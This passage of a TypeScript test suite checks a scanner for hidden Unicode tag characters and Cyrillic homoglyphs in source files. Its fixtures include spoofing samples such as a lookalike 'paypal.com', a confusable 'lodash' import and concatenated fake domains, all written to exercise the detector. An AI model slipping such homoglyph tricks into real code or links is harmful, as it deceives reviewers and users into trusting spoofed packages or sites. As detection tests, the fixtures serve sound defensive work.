        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'tag-block.js'
      );

      expect(stego004.length).toBe(1);
      expect(stego004[0].severity).toBe('high');
      expect(stego004[0].passed).toBe(false);
    });

    it('names the U+E0000-U+EFFFF range its byte check covers', async () => {
      // The byte check matches F3 A0-AF 80-BF with any fourth byte: U+E0000 through U+EFFFF.
      const content = Buffer.concat([
        Buffer.from('const z = "test'),
        Buffer.from([0xF3, 0xA0, 0x80, 0x81]), // U+E0001
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-range.js'), content);

      const findings = await scanForUnicodeStego();
      const stego004 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'tag-range.js'
      );

      expect(stego004.length).toBe(1);
      expect(stego004[0].description).toContain('(U+E0000-U+EFFFF)');
      expect(stego004[0].guidance).toContain('(U+E0000-U+EFFFF)');
    });

    it('names the Unicode blocks in its range instead of calling all of it the Tag block', async () => {
      // #959 — U+E0000-E01FF holds the Tags block (U+E0000-E007F), the
      // Variation Selectors Supplement (U+E0100-E01EF) and two unassigned runs
      // (U+E0080-E00FF, U+E01F0-E01FF). The text called the whole range "the
      // Unicode Tag block".
      const content = Buffer.concat([
        Buffer.from('const z = "test'),
        Buffer.from([0xF3, 0xA0, 0x80, 0x81]), // U+E0001
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-names.js'), content);

      const findings = await scanForUnicodeStego();
      const stego004 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'tag-names.js'
      );

      expect(stego004.length).toBe(1);
      for (const text of [stego004[0].description, stego004[0].guidance]) {
        expect(text).toContain('Unicode Tags block, Variation Selectors Supplement');
        expect(text).toContain('unassigned plane-14 characters (U+E0000-U+EFFFF)');
        expect(text).not.toMatch(/tag block characters|the Unicode Tag block/i);
      }
      expect(stego004[0].message).toBe('Found invisible plane-14 characters (U+E0000-U+EFFFF) in tag-names.js');
    });

    /**
     * #999: U+E0200-EFFFF is unassigned and renders as nothing, like the rest
     * of plane 14, and the display escaper already escapes it. The check read
     * only U+E0000-E01FF, so a file whose only invisible code points lay above
     * U+E01FF raised no finding.
     */
    it('reports plane-14 code points above U+E01FF, at any byte offset and line', async () => {
      const cases: Array<[string, number]> = [
        ['plane14-e0200.js', 0xE0200],
        ['plane14-e02ff.js', 0xE02FF],
        ['plane14-e0fff.js', 0xE0FFF],
        ['plane14-e1000.js', 0xE1000],
        ['plane14-e8000.js', 0xE8000],
        ['plane14-effff.js', 0xEFFFF],
      ];
      for (const [file, cp] of cases) {
        await fs.writeFile(
          path.join(tempDir, file),
          Buffer.concat([
            Buffer.from('const a = 1;\nconst z = "ab'),
            Buffer.from(String.fromCodePoint(cp)),
            Buffer.from('";\n'),
          ]),
        );
      }

      const findings = await scanForUnicodeStego();
      for (const [file] of cases) {
        const stego004 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-004' && f.file === file);
        expect(stego004, file).toHaveLength(1);
        expect(stego004[0].severity).toBe('high');
        expect(stego004[0].passed).toBe(false);
        expect(stego004[0].line).toBe(2);
        expect(stego004[0].message).toBe(`Found invisible plane-14 characters (U+E0000-U+EFFFF) in ${file}`);
      }
    });

    it('reports a plane-14 code point above U+E01FF in a doc file and in a comment', async () => {
      const cp = Buffer.from(String.fromCodePoint(0xE0200));
      await fs.writeFile(path.join(tempDir, 'README.md'), Buffer.concat([Buffer.from('# Title'), cp, Buffer.from('\n')]));
      await fs.writeFile(path.join(tempDir, 'notes.ts'), Buffer.concat([Buffer.from('// '), cp, Buffer.from('\n')]));

      const findings = await scanForUnicodeStego();
      for (const file of ['README.md', 'notes.ts']) {
        const stego004 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-004' && f.file === file);
        expect(stego004, file).toHaveLength(1);
        expect(stego004[0].severity).toBe('high');
      }
    });

    it('does not report the code points just outside plane 14', async () => {
      const cases: Array<[string, number]> = [
        ['plane13-dffff.js', 0xDFFFF], // F3 9F BF BF
        ['plane15-f0000.js', 0xF0000], // F3 B0 80 80
      ];
      for (const [file, cp] of cases) {
        await fs.writeFile(
          path.join(tempDir, file),
          Buffer.concat([Buffer.from('const z = "'), Buffer.from(String.fromCodePoint(cp)), Buffer.from('";\n')]),
        );
      }

      const findings = await scanForUnicodeStego();
      for (const [file] of cases) {
        expect(findings.filter((f) => f.file === file), file).toEqual([]);
      }
    });

    it('the UNICODE-STEGO-001 and -004 definitions `explain` prints use the same names', () => {
      // #959 — the 004 definition's fix text still called U+E0000-E01FF
      // "Plane-14 tag characters" after the scanner's text was corrected.
      for (const id of ['UNICODE-STEGO-001', 'UNICODE-STEGO-004']) {
        const def = getCheckDefinition(id)!;
        for (const text of [def.name, def.description, def.why ?? '', def.fix ?? '']) {
          expect(text, id).not.toMatch(/tag characters|tag block characters|the Unicode Tag block/i);
        }
      }
      expect(getCheckDefinition('UNICODE-STEGO-004')!.fix).toContain('invisible plane-14 characters (U+E0000-U+EFFFF)');
    });

    it('does not duplicate when 001 already flagged tag characters', async () => {
      // U+E0100 = F3 A0 84 80 (triggers 001, should NOT also trigger 004)
      const content = Buffer.concat([
        Buffer.from('const y = "test'),
        Buffer.from([0xF3, 0xA0, 0x84, 0x80]), // U+E0100
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-both.ts'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'tag-both.ts'
      );
      const stego004 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'tag-both.ts'
      );

      expect(stego001.length).toBe(1);
      expect(stego004.length).toBe(0);
    });

    it('reports a tag block in a file whose only 001 candidate is an emoji ZWJ sequence', async () => {
      // Before emoji ZWJ sequences were exempted, UNICODE-STEGO-001 reported the
      // joiner on line 1 and that finding suppressed this check. The tag
      // characters on line 2 are now reported by the check that covers them.
      const content = Buffer.concat([
        Buffer.from('const astronaut = "\u{1F9D1}\u{200D}\u{1F680}";\nconst z = "test'),
        Buffer.from([0xF3, 0xA0, 0x81, 0x81]), // U+E0041
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'tag-after-emoji.js'), content);

      const findings = await scanForUnicodeStego();
      const stego001 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === 'tag-after-emoji.js'
      );
      const stego004 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'tag-after-emoji.js'
      );

      expect(stego001).toEqual([]);
      expect(stego004.length).toBe(1);
      expect(stego004[0].severity).toBe('high');
      expect(stego004[0].line).toBe(2);
    });

    it('does not flag files without tag block characters', async () => {
      await fs.writeFile(
        path.join(tempDir, 'normal.tsx'),
        'export default function App() { return <div>Hello</div>; }\n'
      );

      const findings = await scanForUnicodeStego();
      const stego004 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-004' && f.file === 'normal.tsx'
      );

      expect(stego004.length).toBe(0);
    });
  });

  describe('findSourceFiles behavior', () => {
    it('skips node_modules directory', async () => {
      await fs.mkdir(path.join(tempDir, 'node_modules', 'pkg'), { recursive: true });
      const nmContent = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xEF, 0xB8, 0x80]),
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'node_modules', 'pkg', 'index.js'), nmContent);

      const findings = await scanForUnicodeStego();
      const nmFindings = findings.filter(
        (f) => f.file && f.file.includes('node_modules')
      );

      expect(nmFindings.length).toBe(0);
    });

    it('skips hidden directories', async () => {
      await fs.mkdir(path.join(tempDir, '.hidden'), { recursive: true });
      const hiddenContent = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xEF, 0xB8, 0x80]),
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, '.hidden', 'secret.js'), hiddenContent);

      const findings = await scanForUnicodeStego();
      const hiddenFindings = findings.filter(
        (f) => f.file && f.file.includes('.hidden')
      );

      expect(hiddenFindings.length).toBe(0);
    });

    it('scans nested subdirectories', async () => {
      await fs.mkdir(path.join(tempDir, 'src', 'utils'), { recursive: true });
      const nestedContent = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xEF, 0xB8, 0x80]),
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'src', 'utils', 'helper.ts'), nestedContent);

      const findings = await scanForUnicodeStego();
      const nestedFindings = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-001' && f.file === path.join('src', 'utils', 'helper.ts')
      );

      expect(nestedFindings.length).toBe(1);
    });
  });

  describe('UNICODE-STEGO-005: Homoglyph Confusable Detection', () => {
    it('detects Cyrillic homoglyphs in non-comment code', async () => {
      // U+0410 = Cyrillic A (D0 90 in UTF-8), looks identical to Latin A
      const content = Buffer.concat([
        Buffer.from('const '),
        Buffer.from([0xD0, 0x90]), // Cyrillic A
        Buffer.from('dmin = true;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'homoglyph.js'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'homoglyph.js'
      );

      expect(stego005.length).toBe(1);
      expect(stego005[0].severity).toBe('high');
      expect(stego005[0].passed).toBe(false);
      expect(stego005[0].message).toContain('U+0410');
    });

    it('detects Cyrillic lowercase homoglyphs', async () => {
      // U+0435 = Cyrillic e (D0 B5 in UTF-8)
      const content = Buffer.concat([
        Buffer.from('const t'),
        Buffer.from([0xD0, 0xB5]), // Cyrillic e
        Buffer.from('st = 1;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'homo-lower.js'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'homo-lower.js'
      );

      expect(stego005.length).toBe(1);
    });

    it('skips homoglyphs in comment lines (// prefix)', async () => {
      const content = Buffer.concat([
        Buffer.from('// '),
        Buffer.from([0xD0, 0x90]), // Cyrillic A in a comment
        Buffer.from('dmin note\n'),
        Buffer.from('const x = 1;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'comment-slash.js'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'comment-slash.js'
      );

      expect(stego005.length).toBe(0);
    });

    it('skips homoglyphs in comment lines (# prefix)', async () => {
      const content = Buffer.concat([
        Buffer.from('# '),
        Buffer.from([0xD0, 0x90]), // Cyrillic A in a Python comment
        Buffer.from('dmin note\n'),
        Buffer.from('x = 1\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'comment-hash.py'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'comment-hash.py'
      );

      expect(stego005.length).toBe(0);
    });

    it('skips homoglyphs in block comment lines (* prefix)', async () => {
      const content = Buffer.concat([
        Buffer.from(' * '),
        Buffer.from([0xD0, 0x90]), // Cyrillic A in a block comment line
        Buffer.from('dmin note\n'),
        Buffer.from('const x = 1;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'comment-star.js'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'comment-star.js'
      );

      expect(stego005.length).toBe(0);
    });

    it('reports only one finding per file', async () => {
      const content = Buffer.concat([
        Buffer.from('const '),
        Buffer.from([0xD0, 0x90]), // Cyrillic A
        Buffer.from(' = 1;\nconst '),
        Buffer.from([0xD0, 0x92]), // Cyrillic B
        Buffer.from(' = 2;\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'multi-homo.js'), content);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'multi-homo.js'
      );

      expect(stego005.length).toBe(1);
    });

    it('does not flag files with only ASCII characters', async () => {
      await fs.writeFile(
        path.join(tempDir, 'ascii-only.js'),
        'const admin = true;\nconsole.log(admin);\n'
      );

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter(
        (f) => f.checkId === 'UNICODE-STEGO-005' && f.file === 'ascii-only.js'
      );

      expect(stego005.length).toBe(0);
    });
  });

  describe('UNICODE-STEGO-005: a confusables table is not an attack', () => {
    // Every fixture below is written with the raw letter: the `\u` escapes
    // are this test file's spelling, the scanned file holds the codepoint.
    async function stego005For(file: string, content: string): Promise<SecurityFinding[]> {
      await fs.writeFile(path.join(tempDir, file), content);
      const findings = await scanForUnicodeStego();
      return findings.filter((f) => f.checkId === 'UNICODE-STEGO-005' && f.file === file);
    }

    it('does not report our own stego analyzer under its own name or another', async () => {
      const analyzer = await fs.readFile(
        path.resolve(__dirname, '..', '..', 'src', 'nanomind-core', 'analyzers', 'stego-analyzer.ts'),
      );
      await fs.writeFile(path.join(tempDir, 'stego-analyzer.ts'), analyzer);
      await fs.writeFile(path.join(tempDir, 'util-helper.ts'), analyzer);

      const findings = await scanForUnicodeStego();
      const stego005 = findings.filter((f) => f.checkId === 'UNICODE-STEGO-005');

      expect(stego005).toEqual([]);
    });

    it('does not report a confusable in a trailing line comment', async () => {
      expect(await stego005For('trailing.ts', 'const CYRILLIC_A = 0x0430; // а (a)\n')).toEqual([]);
    });

    it('does not report a confusable on a block comment line without a * prefix', async () => {
      expect(await stego005For('block.ts', '/*\n  а (a)\n */\nconst x = 1;\n')).toEqual([]);
    });

    it('reads code after a block comment whose closing line starts with *', async () => {
      const stego005 = await stego005For('after-block.ts', '/*\n  а (a)\n */\nconst vаlue = 1;\n');
      expect(stego005.length).toBe(1);
      expect(stego005[0].line).toBe(4);
    });

    it('does not report a confusable standing alone in a string literal', async () => {
      // One entry, so no Cyrillic neighbour lets the i18n reading skip it.
      expect(await stego005For('table.ts', "const FOLD = { a: 'а' };\n")).toEqual([]);
    });

    it.each([
      ['concat-middle.js', 'const u = "pay" + "р" + "al.com";\n'],
      ['concat-tight.js', 'fetch("pay"+"р"+"al.com")\n'],
      ['concat-first.js', "const u = 'р' + 'aypal.com';\n"],
      ['concat-last.js', "const u = 'paypal.com'.slice(0,2) + 'р';\n"],
    ])('reports a confusable alone in its own literal in a concatenation: %s', async (file, content) => {
      const stego005 = await stego005For(file, content);
      expect(stego005.length).toBe(1);
      expect(stego005[0].severity).toBe('high');
    });

    it('does not report a lookup table whose entries are not concatenated', async () => {
      expect(await stego005For('table-two.ts', "const FOLD = { a: 'а', e: 'е' };\n")).toEqual([]);
    });

    it.each([
      ['url-in-array.ts', '["pаypal.com"]\n'],
      ['identifier-fn.ts', 'function vаlidate(){}\n'],
      ['import-specifier.js', 'require("lоdash")\n'],
      ['identifier-alone.ts', 'const а = 1\n'],
    ])('still reports HIGH in %s', async (file, content) => {
      const stego005 = await stego005For(file, content);
      expect(stego005.length).toBe(1);
      expect(stego005[0].severity).toBe('high');
    });

    it('still reports a mixed confusable in a prose URL, where // is not a comment', async () => {
      const stego005 = await stego005For('README.md', 'Visit https://pаypal.com to pay.\n');
      expect(stego005.length).toBe(1);
      expect(stego005[0].severity).toBe('high');
    });
  });

  describe('finding properties', () => {
    it('all findings have required properties with correct values', async () => {
      // Create a file that triggers UNICODE-STEGO-001
      const content = Buffer.concat([
        Buffer.from('const x = "'),
        Buffer.from([0xEF, 0xB8, 0x80]),
        Buffer.from('";\n'),
      ]);
      await fs.writeFile(path.join(tempDir, 'check-props.js'), content);

      const findings = await scanForUnicodeStego();
      const stegoFindings = findings.filter((f) => f.file === 'check-props.js');

      expect(stegoFindings.length).toBeGreaterThanOrEqual(1);
      for (const finding of stegoFindings) {
        expect(finding.checkId).toMatch(/^UNICODE-STEGO-\d{3}$/);
        expect(finding.name).toBeTruthy();
        expect(finding.description).toBeTruthy();
        expect(finding.category).toBe('unicode-stego');
        expect(['critical', 'high']).toContain(finding.severity);
        expect(finding.passed).toBe(false);
        expect(finding.message).toBeTruthy();
        expect(finding.file).toBeTruthy();
        expect(typeof finding.line).toBe('number');
        expect(finding.fixable).toBe(false);
        expect(finding.fix).toBeTruthy();
      }
    });
  });
});
